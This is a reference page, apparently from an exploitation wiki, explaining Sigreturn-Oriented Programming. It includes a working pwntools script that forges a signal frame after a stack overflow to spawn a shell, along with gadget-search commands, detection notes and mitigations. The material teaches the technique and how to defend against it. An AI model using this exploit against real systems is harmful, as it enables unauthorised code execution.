# Sigreturn-Oriented Programming (SROP)

> Forge a fake signal frame on the stack and call `rt_sigreturn` so the kernel reloads every register from attacker data, executing an arbitrary syscall from a single gadget.

## Mechanism

!!! note "The invariant"
    When a UNIX signal is delivered, the kernel pushes a **signal frame** (`struct rt_sigframe`, containing a `ucontext`/`sigcontext`) onto the user stack. This frame holds the *entire* saved CPU context: every general-purpose register plus `rip`, `rsp`, and flags. To return from the handler, the kernel-provided trampoline invokes the `rt_sigreturn` syscall (number **15** on x86-64), which **blindly restores the whole register set from whatever the frame at the current `rsp` says** and resumes execution.

    The kernel does not authenticate the frame — it trusts that the bytes at `rsp` were written by itself. SROP abuses this: if an attacker can write a forged `sigcontext` to the stack and reach a `syscall` instruction with `rax = 15`, then a single gadget loads **all** registers (`rdi`, `rsi`, `rdx`, `rax`, `rip`, `rsp`, ...) in one step. This turns one gadget into a fully general "set every register" primitive, useful when conventional `pop rdi; ret`-style gadgets are scarce. Because the frame layout is a stable kernel ABI and the gadget address (e.g. in a static binary or vDSO) can be fixed, SROP is portable and can sidestep ASLR (no GOT/PLT/library dependence) — per Bosman & Bos, *Framing Signals — A Return to Portable Shellcode* (IEEE S&P 2014).

## Walkthrough

The x86-64 `ucontext` saves GPRs at fixed offsets. pwntools' `SigreturnFrame` abstracts the exact layout. A minimal `execve("/bin/sh", 0, 0)` via SROP:

```python
from pwn import *

context.arch = 'amd64'
elf = context.binary = ELF('./vuln')      # static binary with a syscall;ret gadget
p   = process()

# Prerequisites for SROP:
#  1. control of the stack (e.g. stack-buffer-overflow)
#  2. rax = 15 at a 'syscall' (a sigreturn trigger)
#  3. a 'syscall' (or 'syscall; ret') gadget at a known address
#  4. a known address holding the string "/bin/sh"

syscall_ret = elf.symbols['syscall_gadget']   # address of: syscall ; ret
binsh       = elf.symbols['binsh']            # writable mem we filled with "/bin/sh\0"

frame = SigreturnFrame()
frame.rax = constants.SYS_execve   # 59
frame.rdi = binsh                  # path
frame.rsi = 0                      # argv
frame.rdx = 0                      # envp
frame.rip = syscall_ret            # what to run AFTER sigreturn restores context
# frame.rsp can point to a sane stack; rip will be the execve syscall

# Stage 1: pivot rax to 15 and hit a syscall to trigger rt_sigreturn,
# Stage 2: the kernel restores our forged frame -> execve("/bin/sh").
payload  = b'A' * offset            # fill to saved return address
payload += p64(pop_rax_15)          # gadget: pop rax ; ret   (rax = 15)
payload += p64(syscall_ret)         # syscall -> rt_sigreturn consumes frame below
payload += bytes(frame)             # the forged sigcontext

p.sendline(payload)
p.interactive()
```

Expected result — `rt_sigreturn` restores the forged context, then the `rip` syscall runs `execve`:

```
[+] Starting local process './vuln': pid 41207
[*] Switching to interactive mode
$ id
uid=1000(user) gid=1000(user) groups=1000(user)
```

`SigreturnFrame` sets *all* registers including `rsp`/`rip`, so to continue cleanly you must point them at valid memory (pwntools warning: "in order to continue after using a sigreturn frame, the stack pointer must be set accordingly").

??? example "Locating the sigreturn trigger and inspecting the frame"
    ```bash
    # Find a 'syscall; ret' or a constant-15 path:
    $ ROPgadget --binary ./vuln | grep -E ': syscall$|pop rax ; ret'
    0x0000000000401234 : pop rax ; ret
    0x0000000000401016 : syscall ; ret

    # Inspect the frame pwntools builds (offsets are the kernel ABI):
    $ python3 -c "from pwn import *; context.arch='amd64'; \
        f=SigreturnFrame(); f.rax=59; print(hexdump(bytes(f))[:200])"
    00000000  00 00 00 00  00 00 00 00  00 00 00 00  00 00 00 00  ...
    ...
    ```
    On x86-64 the syscall number lives in `uc_mcontext.rax`; the trampoline executes `syscall` with `rax = 15` (`__NR_rt_sigreturn`).

## Detection

- Calls to `rt_sigreturn` (syscall 15) that do **not** originate from a real, kernel-installed signal-trampoline return address are anomalous; seccomp filters and EDR can flag `rt_sigreturn` invoked outside signal handling.
- A stable RSP that suddenly drives a full register reload (large stack content matching a `sigcontext` layout) in syscall-tracing/`strace` is a signature.

## Mitigation

- **seccomp-BPF** can deny or constrain `rt_sigreturn`/`execve`, breaking the chain; modern kernels also support `SECCOMP_RET_KILL` policies.
- Linux can place a per-process random cookie / restrict `sigreturn` (e.g. signal-frame cookies) so a forged frame fails validation.
- Generic stack-corruption defenses raise the bar for the initial pivot: [stack canaries](../mitigation/fortify-source.md), [DEP/NX](../mitigation/no-execute-data-execution-prevention.md), and [ASLR](../mitigation/address-space-layout-randomization.md) — though SROP itself is designed to tolerate ASLR.

## References

- [Bosman & Bos, *Framing Signals — A Return to Portable Shellcode* (IEEE S&P 2014, PDF)](https://www.cs.vu.nl/~herbertb/papers/srop_sp14.pdf)
- [Sigreturn-oriented programming — Wikipedia](https://en.wikipedia.org/wiki/Sigreturn-oriented_programming)
- [pwntools — SigreturnFrame (rop.srop)](https://docs.pwntools.com/en/stable/rop/srop.html)
